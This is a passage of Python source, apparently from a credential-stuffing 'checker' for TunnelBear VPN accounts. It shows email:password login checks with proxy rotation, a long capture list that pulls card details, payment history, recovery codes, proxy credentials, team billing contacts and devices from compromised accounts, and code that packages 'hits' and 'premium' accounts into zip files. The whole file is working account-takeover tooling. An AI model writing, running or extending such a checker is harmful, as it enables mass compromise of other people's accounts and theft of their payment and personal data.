        last = _check_once(email, password, _session(proxy))
        if last.get("verdict") not in ROTATE_VERDICTS:
            return last
        _mark_bad(proxy)
    return last


def check_tunnelbear_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "TunnelBear cookie check not supported; "
                 "use mail:pass.")


def try_tunnelbear_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "TunnelBear has no TV code login."}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Bear type", "bear_type"),
    ("Payment status", "payment_status"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Dunning", "is_dunning"),
    ("Expired", "expired"),
    ("2FA", "twofa"), ("MFA type", "mfa_type"),
    ("MFA status", "mfa_status"),
    ("Yearly purchase", "yearly_purchase"),
    ("Problem", "problem"),
    ("Trial", "trial"),
    ("Data left", "data_left"), ("Data cap", "data_cap"),
    ("Data used", "data_used"),
    ("Data % left", "data_percent_left"),
    ("Data % used", "data_percent_used"),
    ("Unlimited data", "unlimited_data"),
    ("Next data reset", "next_data_reset"),
    ("Billing cycle", "billing_cycle"),
    ("Cancelled", "cancelled"), ("Cancel date", "cancel_date"),
    ("Purchase date", "purchase_date"),
    ("Renewal price", "renewal_price"),
    ("Discount", "discount"), ("GOTB active", "active_gotb"),
    ("Mobile only", "mobile_only"), ("Team role", "team_role"),
    ("Price", "price"), ("Currency", "currency"),
    ("Payment", "payment_method"),
    ("Payment channel", "payment_channel"),
    ("Card on file", "card_on_file"),
    ("Card brand", "card_brand"), ("Card last4", "card_last4"),
    ("Card expiry", "card_expiry"),
    ("Billing country", "billing_country"),
    ("Payments", "payments_count"),
    ("Payments total", "payments_total"),
    ("Payments detail", "payments_detail"),
    ("First payment", "first_payment_date"),
    ("Last payment", "last_payment_date"),
    ("Last payment amount", "last_payment_amount"),
    ("Last payment method", "last_payment_method"),
    ("Last payment product", "last_payment_product"),
    ("Team name", "team_name"), ("Team ID", "team_id"),
    ("Team members", "team_member_count"),
    ("Team admins", "team_admins_count"),
    ("Team members detail", "team_members_detail"),
    ("Team pending invites", "team_pending_count"),
    ("Team pending detail", "team_pending_detail"),
    ("Team domain", "team_domain"),
    ("Team domain signup", "team_domain_signup"),
    ("Team billing contact", "team_billing_contact"),
    ("Team card", "team_card"),
    ("Team dunning", "team_dunning_state"),
    ("Team cancelled", "team_cancelled"),
    ("Team expiry", "team_expiry"),
    ("Devices", "devices_count"),
    ("Device limit", "device_limit"),
    ("Devices detail", "devices_detail"),
    ("Device platforms", "device_platforms"),
    ("Proxy username", "proxy_username"),
    ("Proxy password", "proxy_password"),
    ("Proxy hosts", "proxy_hosts"),
    ("Proxy working", "proxy_working"),
    ("Proxy host", "proxy_host"), ("Proxy port", "proxy_port"),
    ("Username", "username"), ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Password changed", "password_changed"),
    ("Last login", "last_login"),
    ("Recovery codes", "recovery_codes"),
    ("Language", "language"), ("Timezone", "timezone"),
    ("Referral code", "referral_code"),
    ("Country", "country"), ("Member since", "member_since"),
    ("Account age days", "account_age_days"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "is_dunning", "trial",
            "price", "currency", "payment_method",
            "card_brand", "card_last4", "card_on_file"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "bear_type", "payment_status",
      "subscription_status", "is_premium", "plan_active",
      "expiry", "next_payment_date", "days_left",
      "auto_renew", "billing_cycle", "on_hold", "is_dunning",
      "expired", "cancelled", "cancel_date", "purchase_date",
      "renewal_price", "discount", "active_gotb",
      "trial", "price", "currency", "mobile_only",
      "team_role")),
    ("Data", "shield", "🐻",
     ("data_left", "data_cap", "data_used",
      "data_percent_left", "data_percent_used",
      "unlimited_data", "next_data_reset", "devices_count",
      "device_limit", "devices_detail",
      "device_platforms")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_channel", "card_on_file",
      "card_brand", "card_last4", "card_expiry",
      "billing_country", "payments_count", "payments_total",
      "payments_detail", "first_payment_date",
      "last_payment_date", "last_payment_amount",
      "last_payment_method", "last_payment_product")),
    ("Team", "users", "👥",
     ("team_name", "team_id", "team_member_count",
      "team_admins_count", "team_members_detail",
      "team_pending_count", "team_pending_detail",
      "team_domain", "team_domain_signup",
      "team_billing_contact", "team_card",
      "team_dunning_state", "team_cancelled",
      "team_expiry")),
    ("Proxy", "shield", "🛡️",
     ("proxy_username", "proxy_password", "proxy_hosts",
      "proxy_working", "proxy_host", "proxy_port")),
    ("Account", "user", "👤",
     ("username", "email_masked", "email_verified",
      "password_changed", "last_login", "recovery_codes",
      "language", "timezone", "referral_code",
      "country", "member_since", "account_age_days",
      "twofa", "mfa_type", "mfa_status", "yearly_purchase",
      "problem", "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def _cap_view(cap):
    cap = dict(cap or {})
    extra = cap.get("extra_fields")
    if isinstance(extra, dict):
        cap["extra_fields"] = "; ".join(
            "%s: %s" % (k, v) for k, v in extra.items()) or None
    return cap


def plain_capture(cap, mailpass=None):
    line = sc.plain_capture(_cap_view(cap), CAPTURE_ROWS,
                            _FREE_NA, mailpass)
    hosts = (cap or {}).get("proxy_list") or []
    if isinstance(hosts, str):
        hosts = [h.strip() for h in hosts.split(",") if h.strip()]
    if hosts:
        mail = (mailpass or "").split(":")[0] or \
            (cap or {}).get("email_masked") or "account"
        block = ["ProxyCount [%d]" % len(hosts)]
        for h in hosts:
            block.append("  proxy [%s] %s" % (mail, h))
        line = line + "\n" + "\n".join(block)
    return line


def format_tunnelbear_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, _cap_view(cap),
                          CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_tunnelbear_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_tunnelbear_progress(done, total, hits=0, premium=0,
                               free=0, failed=0,
                               stage="checking", skipped=0,
                               elapsed_s=None, last_hits=None,
                               bad=None, errors=None,
                               on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_tunnelbear_summary(results, total, meta=None,
                              stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def _results_view(results):
    out = []
    for r in results or []:
        r = dict(r)
        r["capture"] = _cap_view(r.get("capture"))
        out.append(r)
    return out


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             _results_view(results),
                             source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        _results_view(results), source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, _results_view(results),
                                source_name)
